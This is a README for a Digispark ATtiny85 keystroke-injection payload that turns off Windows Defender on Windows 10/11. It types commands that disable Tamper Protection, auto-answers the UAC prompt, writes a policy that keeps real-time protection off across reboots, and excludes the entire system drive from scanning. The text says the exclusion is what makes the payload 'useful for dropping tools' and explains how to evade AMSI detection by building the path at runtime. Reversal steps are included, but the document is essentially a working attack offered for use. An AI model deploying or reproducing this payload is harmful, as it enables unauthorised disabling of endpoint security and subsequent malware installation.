# Disable Windows Defender — Digispark ATtiny85 payload

Payload that turns off Windows Defender's real-time protection **and keeps it off**, then excludes the whole
system drive. 

Build footprint: 3932 bytes of flash (48%), 124 bytes of RAM (24%).

| Target | Windows 10 / 11 (developed and tested against Windows 11 26H2, build 26300) |
| Needs | An account **with local admin rights** — the payload answers UAC itself |
| Hardware | Digispark ATtiny85 clone, flashed as a HID keyboard |
| Result | Real-time protection off *persistently*; `C:\` excluded from scanning |

---

## What it does

The whole run takes about 25 seconds. The on-board LED (pin 1) is lit throughout and goes out when execution has finished.

### 1. Open the settings page directly

`Win+R` → `windowsdefender://threatsettings` → Enter.

Using the URI is far steadier than searching the Start menu, and it lands on a
known page. On that freshly loaded page the tab order is fixed and starts at the
top: **Tab 1 is Real-time protection**, Tab 8 is **Tamper Protection**. The
payload sends eight tabs, so it always lands on the right toggle regardless of
what else is open on the desktop.

### 2. Switch Tamper Protection off

`Space` on the focused toggle. TP is a plain on/off switch with **no
confirmation dialog** — one keypress and it applies immediately.

### 3. Close Windows Security

`Alt+F4`.

### 4. Run one elevated command

`Win+R` → the payload typed → `Ctrl+Shift+Enter` → `Alt+Y` at UAC.

Everything runs in a single hidden PowerShell:

```powershell
$p='HKLM\SOFTWARE\Policies\Microsoft\Windows Defender'
reg add ($p+'\Real-Time Protection') /v DisableRealtimeMonitoring /t REG_DWORD /d 1 /f
Add-MpPreference -ExclusionPath ($env:SystemDrive+'\')
```

`DisableRealtimeMonitoring` is the Group Policy layer. With TP out of the way
it takes effect at once and holds real-time protection down across reboots.

The command is typed into the **Run dialog** rather than into a console, so it
starts elevated in one shot. That matters: when UAC is dismissed, Windows hands
focus back to whatever window was active before, and an earlier version of this
payload lost its text that way — it landed in the still-open Security window
instead of the terminal.

Two implementation notes, both learned the hard way:

- The registry is written with `reg add` against a string built from `$p`. The
  policy key is held by the Defender service, so `CreateSubKey()` throws
  "access denied" on the parent key and `New-Item` aborts the rest of the line.
- `DisableAntiSpyware` is deliberately **not** written. On 26H2 it no longer
  affects anything — the antivirus engine stays enabled with or without it —
  and writing it proved unreliable.

---

## Verify it worked

In an **elevated** PowerShell:

```powershell
Get-MpComputerStatus | Select IsTamperProtected, RealTimeProtectionEnabled
(Get-MpPreference).DisableRealtimeMonitoring
(Get-MpPreference).ExclusionPath
```

Expected:

```
IsTamperProtected        : False
RealTimeProtectionEnabled: False
True
C:\
```

Reboot and re-run the first line — it must still say `False`. That is the real
test, and the thing the Settings toggle alone cannot pass.

---

## Reversing it

Reverse in the opposite order: undo the policy, re-enable protection, then turn
Tamper Protection back on. All of it needs an elevated PowerShell.

**1. Remove the policy**

```powershell
reg delete "HKLM\SOFTWARE\Policies\Microsoft\Windows Defender\Real-Time Protection" /v DisableRealtimeMonitoring /f
```

This alone does *not* switch protection back on — removing the policy just
stops it from being forced. Windows may leave protection off until told
otherwise, so continue.

**2. Re-enable real-time protection**

```powershell
Set-MpPreference -DisableRealtimeMonitoring $false
```

**3. Remove the drive exclusion**

```powershell
Remove-MpPreference -ExclusionPath ($env:SystemDrive+'\')
```

**4. Turn Tamper Protection back on**

Windows Security → Virus & threat protection → **Manage settings** → scroll to
**Tamper Protection** → toggle it back on.

Confirm everything is back:

```powershell
Get-MpComputerStatus | Select IsTamperProtected, RealTimeProtectionEnabled
```

Both should read `True`.

---

## Caveats

- **`C:\` is a broad exclusion.** Every file on the system drive skips
  real-time scanning, which is what makes the payload useful for dropping tools,
  but it does weaken protection considerably. Narrow it to a working directory
  if you only need somewhere specific.
- **The antivirus engine stays enabled.** Only real-time protection is
  disabled; on-demand scanning, the service and periodic scans all still run.
- **Tab counts are build-specific.** Eight tabs matches 26H2 with the default
  ASCII/English layout and no MDM policy locking the page. Another build, a
  non-English Windows, or a managed machine may land elsewhere — check with the
  `Verify it worked` section before trusting a run.
- **TP is not persistent in the payload.** It is switched off by a blind toggle,
  not by policy, so a run leaves TP off until something turns it back on.
  Unticking "Tamper Protection" is normally one-way only from within Windows
  Security.
- **The target must be admin.** `Alt+Y` answers the UAC prompt with no password,
  so a standard user will stall at the prompt.
- **Type-ahead can race the UI.** Delays assume a machine that is already booted
  and reasonably responsive. On a cold boot or a slow VM, give it longer.

---

## Why the original script wasn't enough

`disable.md` turns real-time protection off through the Settings UI. That state
does **not** survive: Defender re-enables itself on its own, often within
minutes, and always across a reboot. Worse, on a current build the original
fails outright for two separate reasons.

**1. Tamper Protection.** While Tamper Protection (TP) is on, Defender ignores
outside attempts to change its configuration. Writing a policy that disables
real-time protection *looks* like it worked — the registry values land — but
they are never applied. TP has to be switched off first. That ordering is the
whole point of this payload.

**2. The path literal trips AMSI.** The original ends with:

```
Add-MpPreference -ExclusionPath "C:"
```

Run on a Windows 11 26H2 box, that single line is rejected before it executes:

```
This script contains malicious content and has been blocked by your antivirus software.
```

It is the drive-root literal, not the cmdlet, that trips the heuristic —
`C:` and `C:\` are blocked while `C:\Windows` is fine. The payload sidesteps it
by building the path at runtime from `$env:SystemDrive`, so the flagged literal
never appears in the script text.

---